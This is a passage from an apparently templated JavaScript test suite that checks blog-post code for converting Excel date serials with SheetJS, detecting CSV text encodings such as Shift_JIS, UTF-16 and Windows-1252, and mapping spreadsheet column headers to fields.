  assert.deepStrictEqual(left, ["2026-01-05", 5, 60, 4]);
  const timeOnly = runSnippet("UTC", `const bytes = XLSX.write({{ SheetNames: ["S"], Sheets: {{ S: {{ "!ref": "A1", A1: {{ t: "n", v: 0.75, z: "hh:mm" }} }} }} }}, {{ type: "buffer", bookType: "xlsx" }});
    const t = XLSX.utils.sheet_to_json(XLSX.read(bytes, {{ cellDates: true }}).Sheets.S, {{ header: 1, UTC: true }})[0][0];`, "t.toISOString(); // x");
  assert.deepStrictEqual(timeOnly, ["1899-12-31T18:00:00.000Z"]); // a time becomes a date in December 1899
}});
ok("xd: ISO strings back to Date", () => {{
  assert.deepStrictEqual(runSnippet("America/Los_Angeles", "", 'new Date("2026-01-05").toISOString(); // a\\nnew Date("2026-01-05T13:30:00").toISOString(); // b'),
    ["2026-01-05T00:00:00.000Z", "2026-01-05T21:30:00.000Z"]);
}});
ok("xd: no Date cells without cellDates, raw CSV is all text", () => {{
  const ws = {{ "!ref": "A1:A2", A1: {{ t: "d", v: new Date(Date.UTC(2026, 0, 5)) }}, A2: {{ t: "d", v: new Date(Date.UTC(2026, 0, 5, 13, 30)), z: "yyyy-mm-dd hh:mm" }} }};
  for (const opts of [{{}}, {{ cellDates: true }}]) {{
    const back = XLSX.read(XLSX.write({{ SheetNames: ["S"], Sheets: {{ S: ws }} }}, {{ type: "buffer", bookType: "xlsx", ...opts }}), {{ cellNF: true }}).Sheets.S;
    assert.deepStrictEqual([back.A1.t, back.A1.v, back.A2.t, back.A2.v], ["n", 46027, "n", 46027.5625]);
  }}
  const csv = XLSX.read("a\\n12.5\\n2026-01-05", {{ type: "string", raw: true }}).Sheets.Sheet1;
  assert.deepStrictEqual([csv.A2.v, csv.A3.v], ["12.5", "2026-01-05"]);
  assert.deepStrictEqual(XLSX.SSF.parse_date_code(60), {{ D: 60, T: 0, u: 0, y: 1900, m: 2, d: 29, H: 0, M: 0, S: 0, q: 3 }}); // no warning
  assert.strictEqual(XLSX.SSF.parse_date_code(44565, {{ date1904: true }}).y, 2026);
}});
ok("xd: SheetJS reads CSV dates month first unless raw is set", () => {{
  const snippet = {_json.dumps(XD_CSV)};
  for (const tz of ["UTC", "Asia/Tokyo"]) assert.deepStrictEqual(runSnippet(tz, "", snippet), [46085, "31/12/2026", "03/04/2026"]);
  assert.strictEqual(serialToISO(46085, "date").value, "2026-03-04");
}});
ok("xd: dateFormatKind", () => {{
  const cases = {{
    "yyyy-mm-dd": "date", "m/d/yy": "date", "dd/mm/yyyy;@": "date", "[$-409]mmmm d, yyyy": "date", "mmm-yy": "date",
    "mmmm": "date", "d-mmm": "date", "yyyy\\\\-mm\\\\-dd": "date", '"Due "yyyy-mm-dd': "date", 'yyyy"年"m"月"d"日"': "date",
    "yyyy-mm-dd hh:mm": "datetime", "dd.mm.yyyy hh:mm:ss": "datetime", "m/d/yy h:mm AM/PM": "datetime",
    "hh:mm": "time", "mm:ss": "time", "h:mm AM/PM": "time", "[h]:mm:ss": "duration", "[mm]:ss": "duration",
    "0.00": null, "General": null, "#,##0": null, "[Red]0.00": null, "0%": null, "0.00E+00": null, "@": null,
    '"h"0': null, '0.00" days"': null, '#,##0.00 "€"': null, "[$€-407] #,##0.00": null, "_(* #,##0_)": null,
    "0;[Red]-0": null, "": null,
  }};
  for (const [format, want] of Object.entries(cases)) {{
    assert.strictEqual(dateFormatKind(format), want, format);
    assert.strictEqual(XLSX.SSF.is_date(format), want !== null, "SheetJS agrees: " + format);
  }}
  for (const v of [undefined, null, 14]) assert.strictEqual(dateFormatKind(v), null);
}});
ok("xd: serialToISO edge cases", () => {{
  const v = (...a) => serialToISO(...a).value, e = (...a) => serialToISO(...a).error;
  assert.strictEqual(v(46027, "date"), "2026-01-05");
  assert.strictEqual(v(46027.5625, "datetime"), "2026-01-05T13:30:00");
  assert.strictEqual(v(46027.5625, "date"), "2026-01-05");
  assert.strictEqual(v(0.604166666666667, "time"), "14:30:00");
  assert.strictEqual(v(0.75, "time"), "18:00:00");
  assert.strictEqual(v(46027.75, "time"), "18:00:00");
  assert.strictEqual(v(1.25, "duration"), 108000);
  const t1430 = 46027 + 870 / 1440; // 2026-01-05 14:30
  assert.strictEqual(Math.floor((t1430 % 1) * 86400), 52199); // cutting off the decimals gives 14:29:59
  assert.strictEqual(v(t1430, "datetime"), "2026-01-05T14:30:00");
  let cut = 0;
  for (let minute = 0; minute < 1440; minute++) {{
    const serial = 46027 + minute / 1440;
    if (Math.floor((serial % 1) * 86400) !== minute * 60) cut++;
    assert.strictEqual(v(serial, "time"), `${{String(Math.floor(minute / 60)).padStart(2, "0")}}:${{String(minute % 60).padStart(2, "0")}}:00`);
  }}
  assert.strictEqual(cut, 704);
  assert.strictEqual(XLSX.SSF.format("yyyy-mm-dd", 0), "1900-01-00");
  assert.strictEqual(new Date((1 - 25569) * 86400000).toISOString().slice(0, 10), "1899-12-31"); // the one-liner, serial 1
  assert.strictEqual(v(46027 + 86399.6 / 86400, "datetime"), "2026-01-06T00:00:00"); // rounds into the next day
  assert.strictEqual(v(46027 + 86399.6 / 86400, "date"), "2026-01-05");
  assert.strictEqual(v(46027.9999999, "date"), "2026-01-05");
  for (const near of [46027.99999999999, 46027.9999999999, 46027.999999999, 46027.99999999, 46028.000000001])
    assert.strictEqual(v(near, "date"), XLSX.SSF.format("yyyy-mm-dd", near), String(near));
  assert.strictEqual(v(46027.99999999999, "date"), "2026-01-06");
  assert.strictEqual(v(46027.9999999, "datetime"), "2026-01-06T00:00:00");
  assert.strictEqual(XLSX.SSF.format("yyyy-mm-dd", 46027.9999999), "2026-01-05");
  assert.strictEqual(XLSX.SSF.format("yyyy-mm-dd hh:mm:ss", 46027.9999999), "2026-01-06 00:00:00");
  assert.match(e(0.5, "datetime"), /day 0/);
  assert.strictEqual(v(1, "date"), "1900-01-01");
  assert.strictEqual(v(59, "date"), "1900-02-28");
  assert.match(e(60, "date"), /1900-02-29 does not exist/);
  assert.match(e(60.5, "datetime"), /1900-02-29/);
  assert.strictEqual(v(61, "date"), "1900-03-01");
  assert.match(e(0, "date"), /day 0/);
  assert.strictEqual(v(2958465, "date"), "9999-12-31");
  assert.match(e(2958466, "date"), /after 9999-12-31/);
  assert.strictEqual(v(44565, "date", true), "2026-01-05");
  assert.strictEqual(v(46027, "date") , v(46027 - 1462, "date", true)); // 1,462 days apart
  assert.strictEqual(v(0, "date", true), "1904-01-01");
  assert.strictEqual(v(60, "date", true), "1904-03-01"); // no fake day in the 1904 system
  assert.match(e(2957004, "date", true), /after 9999-12-31/);
  for (const bad of [-1, NaN, Infinity, "46027", null, undefined]) assert.match(e(bad, "date"), /not a valid Excel date number/, String(bad));
  assert.match(e(46027, null), /not a date format/);
}});
ok("xd: serialToISO agrees with the SheetJS formatter", () => {{
  let seed = 7;
  const random = () => (seed = (seed * 16807) % 2147483647) / 2147483647;
  for (let i = 0; i < 20000; i++) {{
    const serial = 61 + random() * 60000;
    assert.strictEqual(serialToISO(serial, "date").value, XLSX.SSF.format("yyyy-mm-dd", serial), String(serial));
    assert.strictEqual(serialToISO(serial, "datetime").value, XLSX.SSF.format("yyyy-mm-dd hh:mm:ss", serial).replace(" ", "T"), String(serial));
    assert.strictEqual(serialToISO(serial, "time").value, XLSX.SSF.format("hh:mm:ss", serial), String(serial));
    assert.strictEqual(serialToISO(serial, "date", true).value, XLSX.SSF.format("yyyy-mm-dd", serial, {{ date1904: true }}), "1904 " + serial);
  }}
  for (let serial = 1; serial < 60; serial++) assert.strictEqual(serialToISO(serial, "date").value, XLSX.SSF.format("yyyy-mm-dd", serial));
}});
const xdFile = (wb) => ({{ arrayBuffer: async () => XLSX.write(wb, {{ type: "array", bookType: "xlsx" }}) }});
ok("xd: readSheetCells on a workbook", async () => {{
  const n = (v, z) => ({{ t: "n", v, z }});
  const sheet = {{ "!ref": "B2:C11",
    B2: {{ t: "s", v: "What" }}, C2: {{ t: "s", v: "Value" }},
    B3: {{ t: "s", v: "dd/mm/yyyy" }}, C3: n(46027, "dd/mm/yyyy"),
    B4: {{ t: "s", v: "date-time" }}, C4: n(46027.5625, "dd/mm/yyyy hh:mm"),
    B5: {{ t: "s", v: "time" }}, C5: n(0.75, "h:mm AM/PM"),
    B6: {{ t: "s", v: "duration" }}, C6: n(1.25, "[h]:mm"),
    B7: {{ t: "s", v: "amount" }}, C7: n(12.5, "#,##0.00"),
    B8: {{ t: "s", v: "fake day" }}, C8: n(60, "m/d/yy"),
    B9: {{ t: "s", v: "text" }}, C9: {{ t: "s", v: "05.01.2026" }},
    B10: {{ t: "s", v: "flag" }}, C10: {{ t: "b", v: true }},
    B11: {{ t: "s", v: "error" }}, C11: {{ t: "e", v: 0x2a, w: "#N/A" }} }};
  const rows = await readSheetCells(xdFile({{ SheetNames: ["S"], Sheets: {{ S: sheet }} }}));
  assert.strictEqual(rows.length, 10);
  assert.deepStrictEqual(rows.map((r) => r[1]), [
    {{ value: "Value" }},
    {{ value: "2026-01-05", kind: "date" }},
    {{ value: "2026-01-05T13:30:00", kind: "datetime" }},
    {{ value: "18:00:00", kind: "time" }},
    {{ value: 108000, kind: "duration" }},
    {{ value: 12.5 }},
    {{ value: null, kind: "date", problem: "C8: 1900-02-29 does not exist (Excel's 1900 leap-year bug)" }},
    {{ value: "05.01.2026" }},
    {{ value: true }},
    {{ value: null, problem: "C11: Excel error #N/A" }},
  ]);
}});
ok("xd: readSheetCells handles the 1904 system, built-in formats, CSV and every time zone", async () => {{
  const one = (cell, props) => xdFile({{ SheetNames: ["S"], Sheets: {{ S: {{ "!ref": "A1", A1: cell }} }}, Workbook: props }});
  assert.deepStrictEqual((await readSheetCells(one({{ t: "n", v: 44565, z: "m/d/yy" }}, {{ WBProps: {{ date1904: true }} }})))[0][0], {{ value: "2026-01-05", kind: "date" }});
  assert.deepStrictEqual((await readSheetCells(one({{ t: "n", v: 44565, z: "m/d/yy" }})))[0][0], {{ value: "2022-01-04", kind: "date" }}); // same number, 1900 system
  const typed = XLSX.utils.aoa_to_sheet([[new Date(Date.UTC(2026, 0, 5))]]); // stored with built-in format 14
  const wb = XLSX.utils.book_new(); XLSX.utils.book_append_sheet(wb, typed, "S");
  const back = XLSX.read(XLSX.write(wb, {{ type: "array", bookType: "xlsx" }}), {{ cellNF: true }}).Sheets.S.A1;
  assert.strictEqual(back.z, "m/d/yy");
  assert.strictEqual(XLSX.read(XLSX.write(wb, {{ type: "array", bookType: "xlsx" }})).Sheets.S.A1.z, undefined); // without cellNF there is no format code
  const csv = {{ arrayBuffer: async () => new TextEncoder().encode("Joined\\n03/04/2026\\n2026-03-04\\n").buffer }};
  assert.deepStrictEqual((await readSheetCells(csv)).map((r) => r[0].value), ["Joined", "03/04/2026", "2026-03-04"]);
  const empty = {{ "!ref": "A1:B1", A1: {{ t: "s", v: "x" }} }};
  assert.deepStrictEqual(await readSheetCells(xdFile({{ SheetNames: ["S"], Sheets: {{ S: empty }} }})), [[{{ value: "x" }}, {{ value: null }}]]);
  assert.deepStrictEqual(await readSheetCells(xdFile({{ SheetNames: ["S"], Sheets: {{ S: {{}} }} }})), []);
  const code = `${{dateFormatKind}}\\n${{serialToISO}}\\nconst DAY_MS = 86400000, DAY_ZERO_1900 = Date.UTC(1899, 11, 31), DAY_ZERO_1904 = Date.UTC(1904, 0, 1);
    out.push(serialToISO(46027.5625, "datetime").value, serialToISO(46027, "date").value);`;
  for (const tz of ["America/Los_Angeles", "Asia/Tokyo", "Pacific/Kiritimati"])
    assert.deepStrictEqual(runSnippet(tz, "", code), ["2026-01-05T13:30:00", "2026-01-05"], tz);
}});

// --- blog/decode-shift-jis-windows-1252-utf-16-csv-javascript ---
{DEC_SNIFF}

{DEC_DAMAGE}

{DEC_SCORE}

{DEC_DECODE}

// Runs a snippet as printed and checks every line that ends in a comment holding a
// JSON string (the expected value) or "throws ErrorName".
async function checkCommentedLines(snippet) {{
  const checks = [];
  const body = snippet.split("\\n").map((line) => {{
    const m = /^([^/ ].*?);\\s*\\/\\/ (.+)$/.exec(line);
    if (!m || /^(const|let) /.test(m[1])) return line;
    const want = m[2];
    checks.push(want);
    if (want.startsWith("throws ")) return `try {{ ${{m[1]}}; out.push("no error"); }} catch (e) {{ out.push("throws " + e.name); }}`;
    return `out.push(await (${{m[1]}}));`;
  }}).join("\\n");
  const AsyncFunction = (async () => {{}}).constructor;
  const out = [];
  await new AsyncFunction("out", body)(out);
  assert.strictEqual(out.length, checks.length);
  checks.forEach((want, i) => assert.strictEqual(out[i], want.startsWith("throws ") ? want : JSON.parse(want), want));
  return checks.length;
}}
const hex = (h) => Uint8Array.from(Buffer.from(h.replace(/\\s/g, ""), "hex"));
const DEC_SAMPLES_TEXT = {_json.dumps(DEC_SAMPLES_TEXT, ensure_ascii=False)};
const DEC_SAMPLES_HEX = {_json.dumps(DEC_SAMPLES_HEX)};

ok("dec: the problem lines print what the comments say", async () => assert.strictEqual(await checkCommentedLines({_json.dumps(DEC_PROBLEM)}), 5));
ok("dec: the trap lines print what the comments say", async () => assert.strictEqual(await checkCommentedLines({_json.dumps(DEC_TRAPS)}), 12));
ok("dec: windows-1252 maps every byte, so it never fails", () => {{
  const all = Uint8Array.from({{ length: 256 }}, (_, i) => i);
  const text = decodeStrict(all, "windows-1252");
  assert.strictEqual(Array.from(text).length, 256);
  assert.strictEqual(text[0x80], "€");
  for (const b of [0x81, 0x8d, 0x8f, 0x90, 0x9d]) assert.strictEqual(text.charCodeAt(b), b); // C1 controls
}});
ok("dec: BOMs and UTF-16 without a BOM", () => {{
  const u16le = (s) => Uint8Array.from(Buffer.from(s, "utf16le"));
  const u16be = (s) => Uint8Array.from(Buffer.from(s, "utf16le").swap16());
  const withBom = (bom, b) => Uint8Array.from([...bom, ...b]);
  const csv = "Name\\tCity\\nYui\\t東京\\nAnna\\tKöln\\n";
  for (const [bytes, enc, reason] of [
    [withBom([0xef, 0xbb, 0xbf], new TextEncoder().encode(csv)), "utf-8", "byte order mark"],
    [withBom([0xff, 0xfe], u16le(csv)), "utf-16le", "byte order mark"],
    [withBom([0xfe, 0xff], u16be(csv)), "utf-16be", "byte order mark"],
    [u16le(csv), "utf-16le", "UTF-16 zero-byte pattern"],
    [u16be(csv), "utf-16be", "UTF-16 zero-byte pattern"],
    [u16le("番地,住所\\r\\n一丁目,東京都千代田区\\r\\n"), "utf-16le", "UTF-16 zero-byte pattern"], // 一 is 00 4E: a zero on the other side
  ]) {{
    const r = decodeCsv(bytes);
    assert.strictEqual(r.encoding, enc, enc + " " + reason);
    assert.strictEqual(r.reason, reason);
    assert.strictEqual(r.sure, true);
    assert(!r.text.startsWith("\\ufeff"), "BOM removed");
  }}
  assert.deepStrictEqual(decodeCsv(withBom([0xff, 0xfe, 0, 0], [0x41, 0, 0, 0])), {{ encoding: null, text: null, sure: false, reason: "UTF-32 file: save it as UTF-8 and try again", options: [] }});
  assert.strictEqual(decodeCsv(withBom([0, 0, 0xfe, 0xff], [0, 0, 0, 0x41])).reason, "UTF-32 file: save it as UTF-8 and try again");
  assert.strictEqual(decodeCsv(withBom([0xff, 0xfe], [0x00, 0xd8, 0x41, 0x00])).reason, "looks like utf-16le but is not valid utf-16le"); // lone surrogate
  assert.strictEqual(decodeCsv(withBom([0xef, 0xbb, 0xbf], [0x43, 0xe9])).reason, "looks like utf-8 but is not valid utf-8");
  assert.strictEqual(guessUtf16(new TextEncoder().encode("Name,City\\nYui,Tokyo\\n")), null);
  assert.strictEqual(guessUtf16(new Uint8Array([])), null);
}});
ok("dec: refuses files that are not text", () => {{
  assert.strictEqual(decodeCsv(hex("504b0304 14000600 08000000 2100")).reason, "this is a ZIP file, probably an .xlsx renamed to .csv");
  assert.strictEqual(decodeCsv(hex("d0cf11e0 a1b11ae1 0000 0000")).reason, "this is an old .xls file renamed to .csv");
  assert.strictEqual(decodeCsv(hex("61 00 62 2c 63 0a")).reason, "contains zero bytes: a binary file, or UTF-16 without a byte order mark"); // too short to be UTF-16
  assert.strictEqual(decodeCsv(new TextEncoder().encode("Name,City\\nYui,Tokyo\\u0000\\nAnna,Berlin\\n")).reason, "contains zero bytes: a binary file, or UTF-16 without a byte order mark");
}});
ok("dec: UTF-8 and plain ASCII are read as UTF-8", () => {{
  assert.deepStrictEqual(decodeCsv(new TextEncoder().encode("Name,City\\nYui,東京\\n"), ["shift_jis"]), {{ encoding: "utf-8", text: "Name,City\\nYui,東京\\n", sure: true, reason: "valid UTF-8", options: [] }});
  assert.strictEqual(decodeCsv(new TextEncoder().encode("a,b\\n1,2\\n")).encoding, "utf-8");
  assert.strictEqual(decodeCsv(new Uint8Array([])).text, "");
}});
ok("dec: damaged UTF-8 is flagged with the line, not re-read as a legacy encoding", () => {{
  const bytes = Uint8Array.from([...new TextEncoder().encode("名前,都市\\n山田,東京\\n"), ...hex("4361 66e9 2c50 6172 6973 0a"), ...new TextEncoder().encode("佐藤,大阪\\n")]);
  const r = decodeCsv(bytes, ["windows-1252", "shift_jis"]);
  assert.deepStrictEqual([r.encoding, r.sure, r.reason], ["utf-8", false, "UTF-8 with invalid bytes, first on line 3"]);
  assert(r.text.includes("Caf\\uFFFD,Paris") && r.text.includes("佐藤,大阪"));
  assert.deepStrictEqual(utf8Damage(hex("43 61 66 e9")), {{ share: 0, firstInvalid: 3 }});
  assert.deepStrictEqual(utf8Damage(new TextEncoder().encode("abc")), {{ share: 0, firstInvalid: -1 }});
  assert.strictEqual(utf8Damage(hex("e6 9d b1 41")).share, 1);
  assert.strictEqual(utf8Damage(hex("e6 9d 41")).share, 0); // truncated sequence
  assert.deepStrictEqual(utf8Damage(hex("e6 9d b1 0a ed a0 80 0a")), {{ share: 0.5, firstInvalid: 4 }}); // a surrogate
  assert.strictEqual(utf8Damage(hex("e0 80 80")).firstInvalid, 0); // overlong
  assert.strictEqual(utf8Damage(hex("f4 90 80 80")).firstInvalid, 0); // above U+10FFFF
  assert.strictEqual(utf8Damage(hex("f0 9f 98 80")).share, 1);
  assert.strictEqual(lineAt(hex("41 0a 42 0a 43"), 4), 3);
  assert.strictEqual(lineAt(hex("41 0d 0a 42 0d 0a 43"), 6), 3); // CRLF
  assert.strictEqual(lineAt(hex("41 0d 42 0d 43"), 4), 3); // CR only (old Mac files)
}});
ok("dec: damaged UTF-8 still lists the legacy candidates for a picker", () => {{
  const bytes = Uint8Array.from([...new TextEncoder().encode("名前,都市\\n山田,東京\\n"), ...hex("4361 66e9 2c50 6172 6973 0a"), ...new TextEncoder().encode("佐藤,大阪\\n")]);
  assert.deepStrictEqual(decodeCsv(bytes, ["windows-1252", "shift_jis"]).options.map((o) => o.encoding), ["windows-1252"]); // not valid Shift_JIS
}});
ok("dec: UTF-8 cut off in the middle of a character at the end", () => {{
  const whole = new TextEncoder().encode("名前,都市\\n山田,東京\\n佐藤,大阪");
  for (const drop of [1, 2]) {{
    const r = decodeCsv(whole.subarray(0, whole.length - drop), ["windows-1252", "shift_jis"]);
    assert.deepStrictEqual([r.encoding, r.sure, r.reason], ["utf-8", false, "UTF-8 cut off in the middle of a character at the end (line 3)"]);
    assert(r.text.startsWith("名前,都市\\n山田,東京\\n佐藤,大") && r.text.endsWith("\\uFFFD"));
  }}
  assert.strictEqual(cutCharacterAtEnd(whole), -1);
  assert.strictEqual(cutCharacterAtEnd(new Uint8Array([])), -1);
  assert.strictEqual(cutCharacterAtEnd(hex("41 f0 9f 98")), 1);
  // A Windows-1252 file ending in é (E9) is not mistaken for cut-off UTF-8: the rest is plain ASCII.
  assert.deepStrictEqual([decodeCsv(hex("43 61 66 e9")).encoding, decodeCsv(hex("43 61 66 e9")).sure], ["windows-1252", true]);
}});
ok("dec: UTF-16 without a BOM and without ASCII is refused, not misread", () => {{
  const r = decodeCsv(Uint8Array.from(Buffer.from("東京都千代田区\\n大阪府大阪市\\n", "utf16le")), ["windows-1252", "shift_jis"]);
  assert.strictEqual(r.reason, "contains zero bytes: a binary file, or UTF-16 without a byte order mark");
}});
ok("dec: Node's Blob.text() ignores a UTF-16 byte order mark", async () => {{
  assert.strictEqual(await new Blob([new Uint8Array([0xff, 0xfe, 0x48, 0x00, 0x69, 0x00])]).text(), "\\uFFFD\\uFFFDH\\u0000i\\u0000");
}});
ok("dec: scores in the not-sure rows of the table", () => {{
  const rows = [
    ["kanjiDate:cp932", ["windows-1252", "shift_jis"], [["windows-1252", 1], ["shift_jis", 1]]],
    ["japanese:cp932", ["windows-1252"], [["windows-1252", 0.23]]],
    ["japanese:cp932", ["shift_jis", "gb18030"], [["shift_jis", 1], ["gb18030", 1]]],
    ["cyrillic:cp1251", ["windows-1252", "windows-1251"], [["windows-1252", 1], ["windows-1251", 1]]],
    ["ellipsis:cp1252", ["windows-1252", "shift_jis"], [["windows-1252", 0], ["shift_jis", 0]]],
  ];
  for (const [k, legacy, want] of rows)
    assert.deepStrictEqual(decodeCsv(hex(DEC_SAMPLES_HEX[k]), legacy).options.map((o) => [o.encoding, Math.round(o.score * 100) / 100]), want, k);
}});
ok("dec: a real per-mille sign or dagger in Windows-1252 is a false alarm", () => {{
  for (const hexText of ["4e616d652c526174650a4b6f63682c35890a", "4e616d652c4e6f74650a536d6974682c8631393930"]) {{ // "Koch,5‰", "Smith,†1990"
    const r = decodeCsv(hex(hexText), ["windows-1252", "shift_jis"]);
    assert.deepStrictEqual([r.encoding, r.sure], ["windows-1252", false], r.reason);
  }}
}});
ok("dec: utf8SequenceLength", () => {{
  assert.deepStrictEqual([0x41, 0x80, 0xc1, 0xc2, 0xdf, 0xe0, 0xef, 0xf0, 0xf4, 0xf5, 0xff].map(utf8SequenceLength), [1, 0, 0, 2, 2, 3, 3, 4, 4, 0, 0]);
}});
ok("dec: decodeAs can switch back to damaged UTF-8", async () => {{
  const bytes = Uint8Array.from([...new TextEncoder().encode("名前,都市\\n山田,東京\\n"), ...hex("4361 66e9 2c50 6172 6973 0a"), ...new TextEncoder().encode("佐藤,大阪\\n")]);
  const AsyncFunction = (async () => {{}}).constructor;
  const got = await new AsyncFunction("file", "decodeCsv", "decodeStrict", {_json.dumps(DEC_USE)} + "\\nreturn {{ encoding, text, back: decodeAs('utf-8'), other: decodeAs('windows-1252') }};")(new Blob([bytes]), decodeCsv, decodeStrict);
  assert.strictEqual(got.encoding, "utf-8");
  assert.strictEqual(got.back, got.text);
  assert(got.other.includes("Café,Paris"));
}});
ok("dec: sample counts quoted in step 3", () => {{
  const valid = (keys, e) => keys.filter((k) => decodeStrict(hex(DEC_SAMPLES_HEX[k]), e) !== null).length;
  const western = ["latin:cp1252", "latinEnd:cp1252", "quotes:cp1252", "ellipsis:cp1252"];
  const sjis = ["japanese:cp932", "kanjiOnly:cp932", "halfKana:cp932", "yen:cp932", "kanjiDate:cp932"];
  assert.strictEqual(valid(western, "shift_jis"), 1); // 3 of 4 Windows-1252 samples are not valid Shift_JIS
  assert.strictEqual(valid(sjis, "euc-jp"), 1); // 4 of 5 Shift_JIS samples are not valid EUC-JP
  assert.strictEqual(valid(sjis, "gb18030"), 4); // 4 of 5 Shift_JIS samples are valid GB18030
}});
const DEC_TABLE = [
  // sample, saved as, candidates, expected encoding, expected sure
  ["latin", "cp1252", ["windows-1252"], "windows-1252", true],
  ["latin", "cp1252", ["windows-1252", "shift_jis"], "windows-1252", true],
  ["latin", "cp1252", ["shift_jis"], null, false],
  ["latinEnd", "cp1252", ["shift_jis", "windows-1252"], "windows-1252", true],
  ["japanese", "cp932", ["windows-1252", "shift_jis"], "shift_jis", true],
  ["japanese", "cp932", ["shift_jis", "euc-jp"], "shift_jis", true],
  ["japanese", "cp932", ["windows-1252"], "windows-1252", false],
  ["kanjiOnly", "cp932", ["windows-1252", "shift_jis"], "shift_jis", true],
  ["halfKana", "cp932", ["windows-1252", "shift_jis"], "shift_jis", true],
  ["eucjp", "euc_jp", ["shift_jis", "euc-jp"], "euc-jp", true],
  ["japanese", "cp932", ["shift_jis", "gb18030"], "shift_jis", false],
  ["cyrillic", "cp1251", ["windows-1252", "windows-1251"], "windows-1252", false],
  ["cyrillic", "cp1251", ["windows-1252"], "windows-1252", true], // wrong, and sure: list every encoding your users have
  ["yen", "cp932", ["windows-1252", "shift_jis"], "shift_jis", true],
  ["kanjiDate", "cp932", ["windows-1252", "shift_jis"], "windows-1252", false],
  ["quotes", "cp1252", ["windows-1252", "shift_jis"], "windows-1252", true],
  ["ellipsis", "cp1252", ["windows-1252", "shift_jis"], "windows-1252", false], // a false alarm: … right after é
  ["macRoman", "mac_roman", ["windows-1252", "shift_jis"], "windows-1252", true], // wrong: list "macintosh" if your users have it
  ["macRoman", "mac_roman", ["macintosh", "windows-1252"], "macintosh", false],
];
ok("dec: decision table", () => {{
  for (const [sample, savedAs, legacy, encoding, sure] of DEC_TABLE) {{
    const r = decodeCsv(hex(DEC_SAMPLES_HEX[sample + ":" + savedAs]), legacy);
    assert.deepStrictEqual([r.encoding, r.sure], [encoding, sure], `${{sample}} as ${{savedAs}} with ${{legacy}}: ${{r.reason}}`);
    if (sure && sample !== "cyrillic" && sample !== "macRoman") assert.strictEqual(r.text, DEC_SAMPLES_TEXT[sample]);
  }}
}});
ok("dec: numbers quoted in the post", () => {{
  const bytes = (k) => hex(DEC_SAMPLES_HEX[k]);
  const score = (k, e) => Math.round(plausibility(decodeStrict(bytes(k), e)) * 100) / 100;
  assert.strictEqual(score("japanese:cp932", "shift_jis"), 1);
  assert.strictEqual(score("japanese:cp932", "windows-1252"), 0.23);
  assert.strictEqual(score("japanese:cp932", "gb18030"), 1);
  const japanese = ["japanese:cp932", "kanjiOnly:cp932", "halfKana:cp932", "eucjp:euc_jp"].map((k) => utf8Damage(bytes(k)).share);
  assert.strictEqual(Math.min(...japanese), 0);
  assert.strictEqual(Math.round(Math.max(...japanese) * 100) / 100, 0.31);
  for (const k of ["latin:cp1252", "latinEnd:cp1252"]) {{
    assert.strictEqual(utf8Damage(bytes(k)).share, 0);
    assert.strictEqual(decodeStrict(bytes(k), "shift_jis"), null);
  }}
  for (const k of ["japanese:cp932", "kanjiOnly:cp932", "halfKana:cp932"]) assert.strictEqual(decodeStrict(bytes(k), "euc-jp"), null);
  assert.deepStrictEqual(["japanese:cp932", "kanjiOnly:cp932", "halfKana:cp932", "eucjp:euc_jp"].map((k) => decodeStrict(bytes(k), "gb18030") !== null), [true, true, false, true]);
  for (const k of Object.keys(DEC_SAMPLES_HEX)) assert.strictEqual(decodeStrict(bytes(k), "utf-8"), null, k);
  const ascii = Uint8Array.from([9, 10, 13, ...Array.from({{ length: 95 }}, (_, i) => i + 32)]); // tab, line breaks, printable ASCII
  for (const e of ["utf-8", "windows-1252", "shift_jis", "euc-jp", "gb18030", "windows-1251"])
    assert.strictEqual(decodeStrict(ascii, e), String.fromCharCode(...ascii), e);
  const high = decodeStrict(Uint8Array.from({{ length: 128 }}, (_, i) => i + 128), "windows-1252");
  assert.strictEqual(Array.from(high).filter((c) => /\\p{{Cc}}/u.test(c)).length, 5); // five invisible control characters
}});
ok("dec: plausibility scores", () => {{
  assert.strictEqual(plausibility("Müller, Köln, São Paulo, Ørsted, à la carte, “12,00”, 1.234,50 €, –5"), 1);
  assert.strictEqual(plausibility("plain ASCII"), 1);
  assert.strictEqual(plausibility("山田太郎,東京都"), 1);
  assert.strictEqual(plausibility("ｶﾌﾞｼｷｶﾞｲｼｬ"), 1);
  assert.strictEqual(Math.round(plausibility("“ú–{{") * 100) / 100, 0.33); // 日本 read as Windows-1252
  assert.strictEqual(plausibility("Caf\\uFFFD"), 0);
  assert.strictEqual(plausibility("a\\u0081b"), 0);
  assert.strictEqual(plausibility("S翳 Paulo"), 0); // a lone kanji between Latin letters
  assert.strictEqual(plausibility("\\uFFFD".repeat(100001) + "é".repeat(10)), 0); // only the first 100,000 characters count
}});
ok("dec: readCsvText on a file", async () => {{
  const snippet = {_json.dumps(DEC_USE)};
  const file = new Blob([hex(DEC_SAMPLES_HEX["japanese:cp932"])]);
  const AsyncFunction = (async () => {{}}).constructor;
  const got = await new AsyncFunction("file", "decodeCsv", "decodeStrict", snippet + "\\nreturn {{ encoding, text, sure, reason, options, other: decodeAs('windows-1252'), invalid: decodeAs('euc-jp') }};")(file, decodeCsv, decodeStrict);
  assert.deepStrictEqual([got.encoding, got.sure, got.text], ["shift_jis", true, DEC_SAMPLES_TEXT.japanese]);
  assert.strictEqual(got.invalid, null);
  assert.deepStrictEqual(got.options.map((o) => o.encoding), ["shift_jis", "windows-1252"]);
  assert(got.other.startsWith("\\u017d\\u0081\\u2013\\u00bc")); // the same bytes as Windows-1252
}});
'''
MAP_TESTS = r"""
// --- blog/map-spreadsheet-columns-to-fields-javascript ---
{
%%MAP_NORMALIZE%%

%%MAP_COMPARE%%

%%MAP_FIELDS%%

%%MAP_COLUMNS%%

%%MAP_REMEMBER%%

%%MAP_USE%%

// Short form of a result: field -> header ("?" when not sure), plus unmatched headers, missing fields and sure.
const summary = (r) => ({
  mapped: Object.fromEntries(Object.entries(r.byField).filter(([, m]) => m).map(([k, m]) => [k, String(m.header) + (m.sure ? "" : "?")])),
  unmatched: r.unmatched.map((u) => String(u.header)),
  missing: r.missing,
  sure: r.sure,
});
const run = (headers, samples) => summary(mapColumns(headers, FIELDS, { samples }));

ok("map: the problem lines print what the comments say", async () => assert.strictEqual(await checkCommentedLines(%%MAP_PROBLEM_JSON%%), 6));
ok("map: normalizeHeader", () => {
  const cases = {
    "E-mail": "e mail", "  E-Mail  ": "e mail", "\uFF25\uFF4D\uFF41\uFF49\uFF4C": "email", "\uFF25\uFF0D\uFF4D\uFF41\uFF49\uFF4C": "e mail",
    "\uFEFFName": "name", "Email\u200B": "email", "Sign\u00A0up date": "sign up date", "signupDate": "signup date",
